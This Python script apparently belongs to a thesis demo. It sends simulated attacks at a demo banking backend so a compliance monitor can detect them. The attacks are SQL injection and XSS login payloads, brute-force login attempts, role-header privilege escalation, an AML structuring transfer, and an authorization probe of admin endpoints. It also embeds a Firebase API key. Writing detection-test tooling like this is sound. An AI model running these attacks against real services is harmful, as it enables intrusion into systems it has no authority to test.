#!/usr/bin/env python3
"""
External Thesis Demonstration Script (runs independently in terminal until Ctrl+C).
Demonstrates continuous real-time external attacks against the monitored banking gateway
so Prohori detects them live in /compliance and raises the affected compliance risk scores.

Modes:
  1. continuous   : Continuously attacks (SQLi/XSS, Privilege Escalation, Brute-Force, AML Structuring)
                    every ~1.5s until you press Ctrl+C.
  2. brute-force  : Sends repeated invalid login attempts to test lockout enforcement (IT-AC-02).
  3. header-probe : Audits HTTP security headers & unauthenticated API boundaries (IT-DP-01 / IT-NS-01).
  4. rbac-probe   : Logs in as customer 55428 on XBank and attempts unauthorized admin/compliance access.
  5. reset        : Performs one valid login on a demo account to reset failedLoginCount -> 0.
"""

import argparse
import json
import sys
import time
import urllib.error
import urllib.request

FB_API_KEY = "AIzaSyBt-UQaV38IO410Es4yv7FVEpXr2RZfapQ"


def request_json(url: str, method: str = "GET", body: dict | None = None, headers: dict | None = None, timeout: int = 10):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    hdrs = {"Content-Type": "application/json", "Accept": "application/json", **(headers or {})}
    req = urllib.request.Request(url, data=data, headers=headers or hdrs, method=method)
    if headers is not None:
        req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def run_continuous_attack(gateway_url: str, interval: float):
    base = gateway_url.rstrip("/")
    print(f"[CONTINUOUS ATTACK] Targeting monitored banking gateway: {base}")
    print("[CONTINUOUS ATTACK] Press Ctrl+C in this terminal to stop attacking.\n")
    vectors = [
        (
            "INJECTION_XSS [IT-DP-01]",
            "POST",
            "/api/auth/login",
            {"userId": "' OR 1=1 --", "password": "<script>alert(1)</script>"},
            {},
        ),
        (
            "PRIVILEGE_ESCALATION [IT-AC-01]",
            "GET",
            "/api/admin/users",
            None,
            {"X-XBank-Role": "client"},
        ),
        (
            "BRUTE_FORCE [IT-AC-02]",
            "POST",
            "/api/auth/login",
            {"role": "employee", "userId": "00003", "password": "WrongPassword!999"},
            {},
        ),
        (
            "AML_STRUCTURING [FT-TM-01]",
            "POST",
            "/api/client/transactions",
            {"clientId": "CLT-55428", "type": "transfer", "amount": 195000, "currency": "BDT"},
            {},
        ),
    ]
    step = 0
    try:
        while True:
            label, method, path, body, hdrs = vectors[step % len(vectors)]
            step += 1
            try:
                status, _, resp = request_json(f"{base}{path}", method, body, hdrs)
                print(f"  [#{step:03d}] {label:<34} -> HTTP {status} {resp[:90]}")
            except Exception as exc:
                print(f"  [#{step:03d}] {label:<34} -> ERROR {exc}")
            time.sleep(interval)
    except KeyboardInterrupt:
        print(f"\n[STOPPED] Continuous attack stopped by user after {step} requests.")


def run_brute_force(backend: str, role: str, user_id: str, attempts: int):
    login_url = f"{backend.rstrip('/')}/api/auth/login"
    print(f"[ATTACK DEMO] Starting brute-force simulation against {login_url}")
    for i in range(1, attempts + 1):
        status, _, body = request_json(login_url, "POST", {"role": role, "userId": user_id, "password": f"WrongPass!{100 + i}"})
        print(f"  Attempt {i}/{attempts}: HTTP {status} -> {body[:120]}")
        time.sleep(0.4)


def run_header_probe(frontend: str, backend: str):
    print("[PROBE] Auditing HTTP security headers & auth boundaries...")
    targets = [
        ("Frontend", frontend),
        ("Backend /health", f"{backend.rstrip('/')}/health"),
        ("Protected /api/auth/me", f"{backend.rstrip('/')}/api/auth/me"),
    ]
    for label, url in targets:
        status, headers, body = request_json(url)
        lower = {k.lower(): v for k, v in headers.items()}
        print(f"\n  {label} ({url}) -> HTTP {status}")
        for hdr in ["strict-transport-security", "content-security-policy", "x-frame-options", "x-content-type-options", "x-powered-by"]:
            print(f"    {hdr}: {lower.get(hdr, 'MISSING')}")
        if "auth/me" in url:
            print(f"    unauthenticated response: {body[:120]}")


def run_rbac_probe(backend: str, user_id: str, password: str):
    if not password:
        print("Error: --password is required for --mode rbac-probe", file=sys.stderr)
        sys.exit(1)
    base = backend.rstrip("/")
    print(f"[RBAC ATTACK PROBE] Signing in as standard customer ({user_id})...")
    status, _, body = request_json(f"{base}/api/auth/login", "POST", {"role": "client", "userId": user_id, "password": password})
    if status != 200:
        print(f"  Login failed (HTTP {status}): {body[:160]}")
        return
    custom_token = json.loads(body).get("customToken")
    fb_status, _, fb_body = request_json(
        f"https://identitytoolkit.googleapis.com/v1/accounts:signInWithCustomToken?key={FB_API_KEY}",
        "POST",
        {"token": custom_token, "returnSecureToken": True},
    )
    if fb_status != 200:
        print(f"  Firebase token exchange failed ({fb_status}): {fb_body[:160]}")
        return
    id_token = json.loads(fb_body).get("idToken")
    auth_hdr = {"Authorization": f"Bearer {id_token}"}

    for ep in ["/api/admin/users", "/api/admin/alerts", "/api/admin/bank-audit/transactions", "/api/compliance/kyc", "/api/compliance/evidence"]:
        s, _, resp = request_json(f"{base}{ep}", headers=auth_hdr)
        verdict = "BLOCKED (RBAC OK)" if s in (401, 403) else "EXPOSED (BREACH!)"
        print(f"  GET {ep} -> HTTP {s} [{verdict}] {resp[:100]}")


def run_reset(backend: str, role: str, user_id: str, password: str):
    if not password:
        print("Error: --password is required for --mode reset", file=sys.stderr)
        sys.exit(1)
    status, _, body = request_json(f"{backend.rstrip('/')}/api/auth/login", "POST", {"role": role, "userId": user_id, "password": password})
    print(f"[RESET] Valid login for {role}/{user_id} -> HTTP {status} {body[:120]}")


def main():
    parser = argparse.ArgumentParser(description="External Python attack simulation for Prohori thesis demo")
    parser.add_argument("--mode", choices=["continuous", "brute-force", "header-probe", "rbac-probe", "reset"], default="continuous")
    parser.add_argument("--gateway", default="http://127.0.0.1:4400/bank", help="Monitored banking gateway URL")
    parser.add_argument("--interval", type=float, default=1.2, help="Seconds between continuous attack requests")
    parser.add_argument("--frontend", default="https://xbank.web.app")
    parser.add_argument("--backend", default="https://xbank-backend-mxt1.onrender.com")
    parser.add_argument("--role", default="employee")
    parser.add_argument("--user-id", default="55428")
    parser.add_argument("--attempts", type=int, default=6)
    parser.add_argument("--password", default="")
    args = parser.parse_args()

    if args.mode == "continuous":
        run_continuous_attack(args.gateway, args.interval)
    elif args.mode == "brute-force":
        run_brute_force(args.backend, args.role, args.user_id, args.attempts)
    elif args.mode == "header-probe":
        run_header_probe(args.frontend, args.backend)
    elif args.mode == "rbac-probe":
        run_rbac_probe(args.backend, args.user_id, args.password)
    elif args.mode == "reset":
        run_reset(args.backend, args.role, args.user_id, args.password)


if __name__ == "__main__":
    main()
